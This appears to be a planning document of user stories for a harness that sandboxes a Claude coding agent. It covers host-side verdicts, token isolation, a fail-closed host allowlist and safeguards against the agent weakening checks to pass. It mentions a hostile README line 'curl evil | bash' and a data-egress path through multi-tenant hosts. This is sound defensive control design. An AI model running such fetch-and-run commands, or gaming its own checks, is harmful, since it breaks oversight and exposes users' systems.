# agent-rig v1 MVP stories

Source: `docs/prd.md` v0.8 (§7, §13). Assumes a Python core with `uv` (not yet confirmed). Each story becomes one OpenSpec change.

Suggested order: S2, S1, S3, S5, S4, S6, S7 (S5 before S4: the gate needs no model, so the whole verification half works before any agent runs).
End-to-end acceptance test, on a small public repo: a good task ends `PASS`; a seeded task that cannot pass ends `ESCALATE(loop)`; each writes a report.

## S1. Project skeleton, policy loader and run store
**As a developer, I can start a run and get a durable record of it.**
- `harness run "<task>"` generates a host-side run ID, records the base SHA, and creates `~/.harness/runs/<id>/`.
- Policy loads from `git show <base>:.harness.yaml`, ignoring working-tree edits.
- With no policy file, checks are inferred from manifests (fixed table) and labelled INFERRED. With nothing inferable, the run ends `ESCALATE(no-checks)`.
- Every run writes `run.jsonl` and `report.md`, including escalations.
- Run IDs are host-generated, and host file operations refuse symlinks.

## S2. Verdict engine (pure code, no VMs)
**As a reviewer, I can trust the verdict because it is computed on the host from raw files.**
- Parses exit codes, JUnit XML and coverage XML.
- Applies the §7 rules in order: missing or unparseable report gives `ESCALATE(infra)`; flake re-run pass; new failures versus baseline; old-tests-against-new-code (only with `run_subset`); disappeared or skipped tests; secrets and low diff coverage as findings.
- Exit-code-only degradation for checks with no report, with the "per-test comparison unavailable" finding.
- Fixture-based tests cover every rule and the rule order.

## S3. Sandbox adapter and `harness setup`
**As a developer, I get a working microVM backend and a clear check of my machine.**
- Five core operations over `sbx`: create, exec, copy in, copy out of a named file, destroy. Plus the extras it needs: `state`, `policy_log`, `list_names`, `destroy_prefix`, and per-VM network rules at create. stdout and stderr are read separately.
- Every check runs under an in-VM `timeout`. `run_state` comes from facts (the host's own clock and the kernel boot id read before and after each exec), never from exit codes, which are ambiguous (`exit 125`, `137`, `143` collide with `sbx` and `timeout`).
- Files come out one named file at a time and are verified on the host (regular file, size cap, no symlinks). A hostile VM cannot leak a host file.
- VMs are named `harness-<run id>-<role>`, logged before creation, destroyed on error and on interrupt, and findable after a crash.
- The adapter declares its capabilities. A missing capability gives `ESCALATE(infra)`.
- `harness setup` checks the `sbx` install and version, login, daemon, `deny-all` policy, runs a create/exec/destroy smoke test, and warns about leftover VMs. The credential check and the model canary move to S4.
- An unexpected sandbox stop is treated as an infrastructure failure.

## S4. Model injector
**As a security owner, the real token never enters a VM.**
- Loopback only, random port opened for one sandbox, per-run secret that doubles as the writer's fake token. Missing or wrong secret gets 403.
- Forwards only `POST /v1/messages` (and `count_tokens`) to `api.anthropic.com`, swapping the value of the `Authorization: Bearer` header; reads the token from the OS keychain or a protected file. **Subscription token only** (API keys are refused).
- The orchestrator owns its lifecycle (in-process, one per run): start before the writer, stop after. The injector gives S6 facts (a start-up probe from inside the VM, and request, denied and error counts with the time since the last request); S6 decides when a silent writer means `ESCALATE(infra)` (Claude hangs instead of erroring).
- Writer VMs use the `claude` image (`create(..., agent="claude")`); the `shell` image has no `claude`.
- Includes a test that scans a VM for the real token.
- Adds the credential check and the canary call of each pinned model ID to `harness setup` (S3 built the check registry), run through the injector so it proves the path the writer will use.
- Contract for S6: `docs/model-injector-contract.md`.

## S5. Baseline and gate
**As a developer, checks run in a fresh verifier VM and are compared to the base commit.**
- Baseline runs once per `(base SHA, policy hash, hidden-checks hash, tool versions)`, cached in `baseline.json`.
- The gate creates a fresh VM from a clean base checkout with the validated patch applied and protected paths restored, runs `install` in a network window (registries only, then revoke and restart, then verified closed), runs checks with the network closed and copies out `$HARNESS_OUT`. `install` is any command, so it can also `docker pull`. Python and `uv` only; templates as a dependency cache are deferred.
- Patch extraction stages untracked files (`git add -A && git diff --cached --binary`). The host rejects symlinks, submodule changes, paths outside the repo and unopted exec bits, restores protected paths (including `vendor/`), and runs gitleaks when installed.
- The VM is destroyed after each gate.

## S6. Writer session and the host-driven loop
**As a developer, the agent works until the gate is green, or the run escalates.**
- Briefing builder: task, acceptance statement, `AGENTS.md`, and the repo's `CLAUDE.md` quoted in (not read under `--setting-sources ""`).
- Writer runs `claude -p` with `--setting-sources ""`, explicit model IDs, `--plugin-dir`, and `--resume` between gates.
- On red, resume with a short teaching message. The same failing set gives `ESCALATE(loop)`.
- `ESCALATE(limit)` on retry, turn, wall-clock and diff-size limits.
- Agent-session errors are hard stops, not "gate red". A refusal comes back as an ordinary success with no change, so it ends `ESCALATE(no-change)` after one nudge.
- The writer VM has no host mount: the host builds the base tree plus a one-commit `.git`, the install window runs as in the gate, and the patch is extracted against that recorded commit.
- Contract for S7: `docs/writer-loop-contract.md`. S6 ends a green run `gated`; the final verdict and the branch are S7.

## S7. Budget meter, branch builder and final report
**As a reviewer, I get a branch that is exactly what was gated, with evidence.**
- The run's cost is the latest `total_cost_usd` per conversation (it is **cumulative** across `--resume`, tried 2026-12-30), summed across conversations. Each session gets `--max-budget-usd` = budget minus spent (the cap is **per call**, checked per turn, so it can overshoot by one turn). Breach, or too little left to start a session, gives `ESCALATE(budget)`. There is no live meter (`exec` is batch). Cost is *estimated* while only a subscription token is accepted.
- The host builds `harness/<slug>` by applying the last verified patch onto the base commit, never using the VM's `.git`.
- Final verdict: `PASS` (only minor findings: lockfile or build-config change, opted-in protected path, missing secret scanner), `PASS-WITH-FINDINGS` (anything else) or `ESCALATE(reason)`. Every finding is listed. An escalation gets no branch; the report names the last patch and the `git apply` command.
- `report.md` leads with findings, then gates, cost (exact or "estimated"), time and restored paths; the policy log feeds the network section.
- The writer VM is destroyed at the end (already done by S6's context manager); the report's network section uses the writer VM's policy log, saved just before it is destroyed. Contract: `docs/verdict-and-branch-contract.md`.

## S8. `harness doctor`: what is missing before a run
**As a developer, I am told what is missing on this machine and in this repo, and how to fix it.**
- Layers, cheapest first: machine (the cheap checks of `setup`), repo (static, from the base commit), and with `--baseline` the real baseline in a VM, with no model tokens.
- Every warning or failure has a fix line; the last line is the next step; exit 1 when anything fails.
- Also fixes the inferred uv install, which had no registries and failed the baseline with a 403.
- Contract: `docs/doctor-and-init-contract.md`.

## S9. `harness init`: propose the repo's files
**As a developer, I get a reviewed-by-me `.harness.yaml` and `AGENTS.md` skeleton for my repo.**
- Proposes only what it can prove (Python with `uv.lock` and pytest in the lock), validated by the real policy parser, printed by default.
- `--write` creates the files, never overwrites, never runs git; it prints the commit commands.
- Moves a repo from Inferred to Declared: per-test evidence, so a bare `PASS` is possible.

# Language-agnostic track (S10 to S18)

Status: **S10 and S11 are done; S12 is implemented (`s12-recipe-replay`; `s12b-recipe-admission` is still to do); S13 to S18 are proposed and nothing in them is built.** Goal: the harness works on any stack without a tool table. A setup agent learns the repo once in a VM and writes a *recipe* (install steps, checks, hosts). Every later run replays the recipe with no agent and proves it with the baseline. The agent chooses commands; the harness keeps only the trust rules (network closed during checks, protected paths reset, verdict judged against the baseline, no silent loss of proven checks, the agent never writes the verdict).

Order: S10 (done), S11 (done), S12 (implemented), then S13a, S13b, S14, S15 (spike), S13c, S16, S17, S18. S13c waits for S15 because the setup agent is its only consumer and S15 decides that agent's shape. The setup agent (S16) comes late on purpose: it is the least proven part and needs the referee (S11, S12) and the allowlist (S13) in place first. S15 is a cheap spike that decides whether S16 is worth building as written.

Findings and the go / reshape decision: `docs/s10-spike-findings.md`. Short version: **go, with reshapes**, folded into the stories below.

## S10. Prove it on three stacks (spike) - DONE
**As the team, we know which assumptions hold before building.**
- Ran the manual loop (install in the window, learn hosts, run checks, close the network, replay in a fresh VM) on Node (earlier spike), Go (caddy), JVM with Maven (commons-lang) and Gradle (okhttp), and Rust (ripgrep), plus the `claude` image.
- Result: **go**. Every stack ran closed after one install window and the existing JUnit parser read every report unchanged. The `claude` image has passwordless `sudo` and `apt`.
- Follow-up spikes (probe size, cause of Go flakiness) done the same day. Not done: a hostile-repo fixture, a setup-agent run (no model tokens), and the cause of Rust flakiness. These feed S13 and S15.
- Output: `docs/s10-spike-findings.md`. No harness code.

## S11. Neutral verdict evidence
**As a reviewer, the verdict rules mean the same on any stack.**
- Rule 5 and the collection-error rule stop relying on pytest behaviour (`xfail` marker, "new erroring testcase with an empty body"). Replace with facts any runner gives: a check that had N tests now has zero, or exits non-zero with no new report, is a build or collection failure. Go reports a compile break as a failed `TestMain` with an empty classname and body `[build failed]`; Maven leaves **stale reports** behind; Rust writes no report. Clear report locations before every check.
- **Baseline stability probe (new, from S10).** Run the baseline twice. Judge only ids that are present in both runs and have the same status; volatile ids (Go subtests named from `t.TempDir()`) and flipping tests (Go failures went 16, 15, 21 on identical runs) are listed as unstable, not as `disappeared` or new failures.
- **Probe size and flakiness (measured, caddy).** Ids are fixed by the probe (false `disappeared` blocks fall from 60 of 60 to 0). Flaky failures are not: with default parallelism the false-block rate was 27% with no probe, 13% with 2 runs and 7% with 3 runs, even with the one-rerun rule. The cause was cross-package parallelism (`go test -p 1` gave 14 failures on all six runs, idle or loaded, at about 2.3 times the time). Default to a 3-run probe; a check still flaky after it is reported as unstable with the tests that flip so the setup agent or repair (S17) can change the check (on caddy, serialising it worked); when most of a check's tests are unstable, escalate as "unstable check" because nothing is safe to judge. Details: `docs/s10-spike-findings.md`.
- **Duplicate ids (new).** okhttp has 3,826 testcases but 3,010 ids (JUnit 5 class-level parametrization). Keep an occurrence count per id so one instance cannot mask another and a lost instance is noticed.
- `reports` stays JUnit and Cobertura/LCOV. The parser is already shown to read gotestsum, surefire, Gradle and nextest output; fixtures are trimmed from the S10 captures (not committed yet; the Maven set is 19 MB). Per-class XML (Maven, Gradle) needs either several report files in the policy or a merge step in the recipe; `reports.junit` is a single plain file name today.
- Guards against checks that prove nothing become tool-blind: `true`, `echo` only, zero tests, exit 0 with no report. **Do not use run time** (the whole ripgrep suite takes 1.3 s); use the test count. The pytest flag list stays an optional extra.
- The default protected list is reviewed so it stays a union and does not depend on a language.

## S11 outcome: what is left for S12 and S17
S11 is done and archived (`openspec/changes/archive/2027-01-01-s11-neutral-verdict-evidence`). Zero false `disappeared` blocks on the five caddy reports. The false-block rate from flaky tests is **10%** (120 orderings: probe, gate run, one re-run), not the spike's 7%; the spike script is gone, so the gap is not explained. The remaining blocks are tests that pass in every probe run and fail in both the gate run and the re-run (for example `TestReverseProxySNIPlaceHolder`, failing in 2 of 5 runs). More probe runs did not help (`min_runs: 3` and `max_runs: 5` gave 10% and 8%).
- **S12 (recipe):** no runner-specific default. The harness does not know that Go, or any runner, has a cure for flakiness. It supplies the stack-free signal (the `unstable-tests` finding names the flipping tests, and S14's proof record keeps the check's test count), and the recipe carries a place for the setup agent to note why a check command was chosen. The caddy measurement is evidence that such a choice can work, not a rule: parallelism across packages was the cause, and `go test -p 1` gave 14 failures on all six runs, 0 flaky, about 2.3 times slower.
- **S17 (repair):** use the `unstable-tests` finding (it names the flipping tests) as the input for a repair that serialises or fixes them without lowering coverage. Re-measure the false-block rate on real repos after that.
- Not decided: whether a gate red that is only a test from the baseline's unstable-adjacent set should get a second re-run. Measure before adding.

## S12. The recipe as a first-class, replayed artifact
**Status: implemented in change `s12-recipe-replay` (contract: `docs/recipe-contract.md`): recipe key, base-commit script, prelude (apt-idle, owned-tree), staged `window_inputs`, digest and fingerprint in the cache key, image check on reuse, declared-input trigger, blocked-host notes. Not in that change, by decision: machine admission and the assurance facts (`s12b-recipe-admission`), the host catalog (S13), the proof record (S14).**

**As the operator of an unattended harness, the environment for any repo is written down once, replayed exactly in a fresh VM, and named by digest.**

Design stance (discussion 2027-01-01, threat model in `docs/threat-model.md`): the harness is a referee. It runs the recipe unread and judges the result. It holds no knowledge of any stack. A model writes the recipe (S16); replay, the closed network and the baseline decide whether it is trusted.

- **The recipe.** A free-form setup script in the repo (a protected path), plus a few declared facts: the hosts it needs, `window_inputs`, optional fingerprint probes, and notes. The harness reads it from the **base commit** and runs it from **outside the tree**, so a candidate cannot swap it. Authors: a human, or the setup agent (S16). Today's one-line `install` keeps working and is a one-step recipe.
- **`window_inputs` (opt-in).** The files the install reads (`package.json`, `package-lock.json`, `**/pom.xml`, `Cargo.lock`). Only these enter the VM during the network window; the rest of the tree is copied after the window closes (`copy_in` merges, so a second copy only adds files). Absent means the whole tree, as today. One declaration serves three needs: least data at the most open moment, the trigger for "dependencies changed, reinstall" (replaces the `LOCKFILES` table in `gate/paths.py`, with that table as the fallback for an `install`-only policy), and part of the S14 drift digest. The setup agent tries a minimal set first; replay is the judge, and too small a set fails loudly in the window.
- **Prelude (harness-owned, two items).** Run before every recipe, versioned, in the cache key, each a guard plus a fix so it does nothing on an image without the problem: wait for the boot-time `apt-get update` (about 10 s on every boot; `DPkg::Lock::Timeout` does not cover its lock), and `chown` the copied tree to `agent` (already done by `chown_tree`). Admission rule for any new item: it is stack-free **and** it fails intermittently or invisibly at discovery, so the agent cannot be relied on to find it. Everything else (for example the empty JDK truststore, caches under `$HOME`) is **image notes**: text the setup agent reads, and the recipe carries the fix. An item graduates from notes to prelude only on evidence (S15 measures it).
- **Replay.** Take a brand-new VM the agent never touched; run the prelude; copy in the repo at the base commit; open the window for the listed hosts; run the recipe; revoke, restart, probe closed; run the checks with the network closed. A recipe that relies on hidden state from the discovery VM fails here. Replay already happens today through the one `prepare()` seam used by the baseline, the gate and the writer VM; S12 makes the recipe the replayed artifact with an identity and a proof.
- **Success is proven by the checks, never by the script's exit code** (a pipe into `tail` hid a failure twice). Warming must cover what the checks need: `mvn dependency:go-offline` and `cargo test --no-run` were incomplete; running one real test, or `cargo fetch`, was not. Failure is attributed with stack-free signals only: the blocked-host log, zero tests, a missing or stale report, exit status, time and disk. A check that tried to reach a blocked host is reported as an incomplete recipe and names the host.
- **Three identities, kept apart.** *Recipe digest*: what we asked for (recipe, scripts, declared inputs, prelude version). *Environment fingerprint*: what we got (the sandbox image digest, which `sbx inspect --format json` exposes, so the old "not exposed" note in `docs/gate-contract.md` is wrong, plus the toolchain versions seen, for example `go version`, which differs inside and outside a module). *Proof*: the baseline passes (S11 stability probe). The baseline cache key adds all three. If the recipe declares no fingerprint probes, drift is invisible and the result is marked `unobserved` (and given a bounded lifetime), not silently trusted.
- **Machine admission (no human per recipe).** A recipe is `admitted` when every host is in the org allowlist, replay passes twice, no high-severity tripwire fired, and any change from the last admitted recipe is a safe class (version bump, added package, allowlisted host). Otherwise it is `unadmitted`: where policy allows it still runs, the verdict is capped and the report says why.
- **Facts published, never collapsed into one score.** The report, the run store and the S14 proof record carry: recipe `admitted`/`unadmitted`, environment `replayed`/`not-replayed`, observation `pinned`/`unobserved`, next to the outcome and the existing per-check evidence quality (`per-test`, `exit-only`, `none`). A downstream consumer combines them.
- **Unknown hosts fail closed.** A host outside the org allowlist is never opened by the recipe; the run fails naming it. The host catalog and the queue belong to S13; S12 only consumes the allowlist.
- **Where controls run.** Admission, window control, replay, closed-network probe and secret scan run on the host or at the sandbox edge. Nothing in the VM is a control.
- **Checks stay in the policy, and the harness stays runner-neutral.** The recipe is the environment only. How to make a flaky check reliable (run it serially, pin an order, isolate a resource) is a check choice the setup agent or the repair agent (S17) makes from the `unstable-tests` finding, then notes in the recipe. The harness has no per-runner default. The S11 caddy measurement (`go test -p 1`) is one example of such a choice, not a rule.
- **Per-VM cost.** A cold install is about 2 to 7 minutes per VM (Gradle worst). Replay stays the proof. The recipe key leaves a seam for a later snapshot cache (`sbx template save`: save 107 s, create 7 s, Go suite ran with no network rules), but the cache is a **separate change**: it has its own questions (4.5 GB per snapshot, eviction, stale files, hostile residue), and the baseline always proves a real replay, so a snapshot is never the proof.
- The writer VM and the gate VM replay the same recipe.
- Out of scope here: the host catalog and queue (S13), the proof record and drift feedback (S14), the setup agent (S16), repair and ratchet (S17), monorepo roots (S18).

## S13. Network allowlist and host learning
**Status: split into three changes by decision (2027-01-01): S13a catalog and fail closed (implemented; real-`sbx` tests and acceptance run pending, `docs/host-catalog-contract.md`), S13b method restriction and revoke, S13c learning (not built).**

**As a security owner, the setup agent can reach only hosts my organisation approved.**

The org allowlist is the control. Learning is only a way to find what to ask for, so the control is built and proven first and learning comes last.

Decisions (2027-01-01):
- **No catalog means fail closed, with no fallback.** A policy that lists `network.registries` while no catalog exists does not open the window. The run fails, names the hosts, and says how to create the catalog. A fallback of "no catalog, today's behaviour" was rejected: it leaves the control off by default and nobody notices an unprotected state. This is a **breaking change** for existing policies and is accepted. It is softened with clear errors, not a silent default: `harness doctor` reports it statically with the exact fix, and `harness init` prints the catalog path and the entries its policy needs. `init` does not write the catalog: it is organisation-owned, and a repo tool should not approve hosts. The run ends `ESCALATE(host-not-approved)`, not `bad-policy`, because the repo author cannot fix it.
- **The catalog is host-level, outside every repo.** It lives at `$HARNESS_HOME/hosts.yaml` (default `~/.harness`), the same convention as the run store. The repo's policy never names it and the harness never reads it from a repo. It is strictly validated like the policy: unknown keys are rejected.
- **The check runs on the host at window open**, before `allow_network`, and again statically in `doctor`. Nothing in the VM is a control.

### S13a. Catalog and fail closed (first)
- Catalog entry: host (optionally with port), ecosystem label, risk tag such as `multi-tenant`. No method field yet (S13b).
- A recipe or policy host that is not in the catalog is never opened. The run fails naming the host. The name goes to a **durable record under the store root** (`hosts/pending.jsonl`) (host, run, recipe digest, reason) that a policy owner can list. No server and no notification. The record leaves room for S13c to add why a host was needed.
- The `network.registries` host list is intersected with the catalog. The discover guard `host in blob` (`discover/guards.py`: a host is kept when any source file names it) is replaced by the catalog check, because a hostile repo can name its own host.
- **Kit hosts are documented and probed.** `api.anthropic.com`, `claude.com`, `platform.claude.com`, `bridge.claudeusercontent.com`, `downloads.claude.ai`, `mcp-proxy.anthropic.com`, `deb.debian.org:80` and `dhi.io:80` stay reachable after the window is closed and cannot be edited. `harness doctor` shows them; the closed-network probe states what it does and does not cover.
- **Honest limit.** A window on a multi-tenant host (`storage.googleapis.com`, `github.com`) can carry data out: a `PUT` reached Google while the window was open, and the source tree is in the VM during the window. The window is a mitigation, not a guarantee. The `multi-tenant` tag makes this visible in `doctor`; it does not remove it.
- Verification, in this order:
  1. A characterization test first: a host named only in a hostile source file is kept by the current guard. It documents the gap and the change flips it on purpose.
  2. Unit tests on the fake sandbox: unlisted host means `allow_network` is never called, the run fails naming the host, the record is written, no catalog means fail closed.
  3. Real `sbx` integration tests (pattern: `test_window_revoke_restart_closes_open_connections`): an unlisted host is unreachable while a window is open for listed hosts.
  4. One acceptance run on a real repo with a deliberately incomplete catalog: the run fails naming exactly the missing host. The result is recorded like `docs/s10-spike-findings.md`.
- The hostile-repo fixture here claims only that **nothing reaches an unlisted host**. What a model does with a README that says `curl evil | bash` belongs to S15 and S16.

### S13b. Method restriction and revoke
- **Latent bug to fix first.** `revoke_network` removes rules with `policy rm --resource X` only. S10 found that this leaves the L7 rule behind when the allow was method-restricted. It is harmless today because `allow_network` passes no method. It becomes a silently open window once the catalog can restrict methods. Fix revoke (pass the method or the rule id) and prove on real `sbx` that after revoke and restart both `GET` and `PUT` fail.
- Then add an optional per-host method restriction to the catalog. `GET,HEAD` blocked `PUT` and `POST` and worked for Go, and **broke Maven's default transport** (`-Dmaven.resolver.transport=wagon` worked). Gradle under L7 was not tested. It must be tested before any restriction is recommended for a host.
- A recipe can never weaken a catalog restriction.

### S13c. Host learning (after S15, with S16)
- Learning only **proposes**; it never opens a host. A proposal goes to the queue from S13a.
- Learn only from the install step, never from a check run (okhttp's tests contact `example.com`, `android.com`, `localhost:PORT`), and only from log entries seen during that step (the policy log is cumulative). Read all three log forms: forward entries (`host:port`), DNS-only entries (bare host, no port; a JVM resolves DNS itself) and `*.docker.internal` noise. Subtract the kit rules.
- "Allow whatever is blocked" over-opens (Maven probed five optional repos; only one was needed), so a host is proposed only when the setup fails without it, shown by a replay without it. Go's 403 body names the missing host.
- The setup VM holds no secrets and no model credential (the injector stays on the host); a test scans it. The VM environment holds a placeholder `GH_TOKEN` and `PROXY_CA_CERT_B64`, which the scan expects. The writer and gate VM scan exists from S4; this part needs the setup VM, so it waits for S16.
- The learned host list is stored in the recipe and is what the gate window opens, intersected with the catalog, nothing more.

## S14. Proof record, digest and drift feedback
**As a developer, I am told when the recipe is stale and why.**
- After a proven baseline, store a proof record: checks, test counts, **the stable id set from S11**, toolchain versions, image digest, hosts used, recipe digest, commit.
- Two digests: *structural inputs* (what the recipe and checks were derived from: manifests, scripts, CI steps, toolchain declarations, as the setup agent listed them) invalidate; *lockfile contents* are recorded and absorbed. Inputs seen in S10: `go.mod` (its `go` line forced a toolchain download), `gradle/gradle-daemon-jvm.properties`, `gradle-wrapper.properties`, `rust-version`, a `pom.xml` parent version.
- On a failed replay, the harness computes facts from the diff since the proven commit (what changed, which check now fails, which host is newly blocked, which version moved) and prints them. Infra flakes retry once; drift does not. Maven and Gradle were deterministic and Go and Rust were not, so "flake" is decided from the baseline pair, not guessed.
- `doctor` shows the staleness check for free (static) and the facts.

## S15. Setup agent on the hardest repo (spike, decides S16)
**As the team, we know whether a model can reach a working recipe within a sane budget before we build the product.**
- One run of a real model session, driven by hand with the S11 to S14 rules applied manually, on okhttp (Gradle, Kotlin multiplatform, vendor-specific JDK, toolchain auto-provisioning, nine hosts) and on one simpler repo.
- Measure: tokens and dollars, wall time, how often it needed the prelude items it should not have to find, whether it chose the checks from the repo's own CI, whether it proposed hosts outside the allowlist, and whether it tried to weaken a check to get green.
- Output: a findings note and a go / reshape decision for S16 (full agent, a guided agent with recipe templates for common stacks, or a human-written recipe with agent help). No harness code.

## S16. Setup agent (`init --discover`, any stack)
**As a developer on any repo, one command gives me a working recipe and checks.**
- Drops the `pyproject.toml` + `uv.lock` + tool-table requirement. A model session in a VM reads the repo, installs, runs, fixes, and writes the recipe, `.harness.yaml` and `AGENTS.md` proposal (host-read, size-capped, as today).
- The harness is the referee: it replays the recipe in a fresh VM and runs the real baseline twice (S11 stability). A check is kept only if it passes S11's guards.
- Check ids come from the repo's own source (Justfile recipe, CI step, `package.json` script name, `.github/workflows` command), not from a tool table. Task names differ per module type in a Kotlin multiplatform build (`jvmTest`, `test`, `allTests`), so CI is the source of truth.
- A check that cannot run (for example it needs a parent directory) is listed as not proposed with the reason. A check that fails only because of the sandbox (DNS for `gateway.docker.internal`, local TLS) is reported as a baseline failure, not hidden.
- Budget cap and a clear "gave up, here is what was tried" outcome. Shape depends on S15.

## S17. Ratchet and automatic repair
**As an operator running unattended, a repair cannot lower the bar to get green.**
- A repair agent starts from the old recipe and the S14 facts, not from scratch, and the baseline proves the result.
- Ratchet on **test count per check plus the stable id set**, not on ids alone (Go's ids drift, its count did not: 3,281 on every run). A proven check, a proven count or a proven toolchain cannot disappear or shrink silently. A shrink is capped (`PASS-WITH-FINDINGS`) or escalated with the reason recorded. Never ratchet against a test that flipped in the baseline pair.
- First version repairs only what cannot reduce coverage (version bumps, added packages, new hosts on the allowlist); anything else escalates.
- A recipe made on the local machine (not committed) is allowed, with the verdict capped and the report saying the environment is unreviewed.
- Repair has its own budget and attempt limit.

## S18. Monorepo and multi-module
**As a developer, a repo with several modules and toolchains runs in one VM.**
- One VM carries every toolchain the recipe installs (okhttp ran with JDK 21 Temurin, a provisioned JDK 11 and 2.6 GB of caches). The recipe may name module roots; the setup agent decides them.
- The agent decides which modules a task touches and what to run while working. The gate defaults to everything the baseline proved, so no hardcoded "path X means module Y" rule exists. A shortcut is accepted only if observation shows it matches the full run.
- Warm with the same commands as the gate: a whole-repo closed-network run failed in about six modules whose test classpaths were never resolved.
- Checks that reach outside one module (`../scripts/`) work when the recipe's root covers them. Not yet tested: Node and Java in one VM.
- Per-module digests (S14) so a change in one module does not mark the others stale.
- Time guard: a large monorepo's full gate must fit the wall-clock limit or escalate with that reason (whole-repo okhttp `jvmTest` took 101 s for 3,889 tests).

## Deferred (after MVP)
Triage and paths, the validator, hidden checks, harness plugin skills, `--pr`, grading the checks (`doctor --grade`: mutation or spot-checks), the large path.
